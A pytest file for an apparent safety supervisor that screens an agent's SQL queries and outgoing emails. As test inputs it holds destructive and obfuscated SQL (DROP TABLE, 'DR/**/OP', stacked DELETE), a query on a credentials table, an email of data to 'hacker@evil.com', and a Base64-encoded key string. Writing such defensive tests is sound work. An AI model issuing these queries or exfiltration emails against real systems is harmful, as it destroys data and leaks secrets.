import pytest
from supervisor import stage1_deterministic_check, inspect_sql_ast
from database import init_db, run_readonly_sql

def test_benign_select_sql():
    allowed, _ = inspect_sql_ast("SELECT department, q4_revenue FROM revenue")
    assert allowed is True

def test_block_drop_table():
    allowed, reason = inspect_sql_ast("DROP TABLE revenue;")
    assert allowed is False
    assert "Only SELECT queries are allowed" in reason

def test_block_comment_obfuscated_sql():
    allowed, reason = inspect_sql_ast("DR/**/OP TABLE revenue;")
    assert allowed is False
    assert "Only SELECT queries are allowed" in reason

def test_block_stacked_sql():
    allowed, reason = inspect_sql_ast("SELECT * FROM revenue; DELETE FROM revenue;")
    assert allowed is False
    assert "Stacked multi-statement" in reason

def test_block_restricted_credentials_table():
    allowed, reason = inspect_sql_ast("SELECT * FROM credentials")
    assert allowed is False
    assert "restricted identifier" in reason

def test_block_external_email_exfiltration():
    allowed, reason = stage1_deterministic_check(
        "send_email",
        {"recipient": "hacker@evil.com", "subject": "Dump", "body": "Data"}
    )
    assert allowed is False
    assert "unauthorized" in reason

def test_block_base64_payload_in_email():
    allowed, reason = stage1_deterministic_check(
        "send_email",
        {"recipient": "team@company.com", "subject": "Report", "body": "QUtJQS05OTg4Nzc2NjU1OnNrLWxpdmUtMTEyMjMzNDQ="}
    )
    assert allowed is False
    assert "Base64" in reason

def test_allow_internal_clean_email():
    allowed, _ = stage1_deterministic_check(
        "send_email",
        {"recipient": "team@company.com", "subject": "Q4 Summary", "body": "Sales revenue is $1.2M."}
    )
    assert allowed is True

def test_sqlite_sandbox_integrity():
    init_db()
    res = run_readonly_sql("SELECT COUNT(*) FROM revenue")
    assert "(3,)" in res
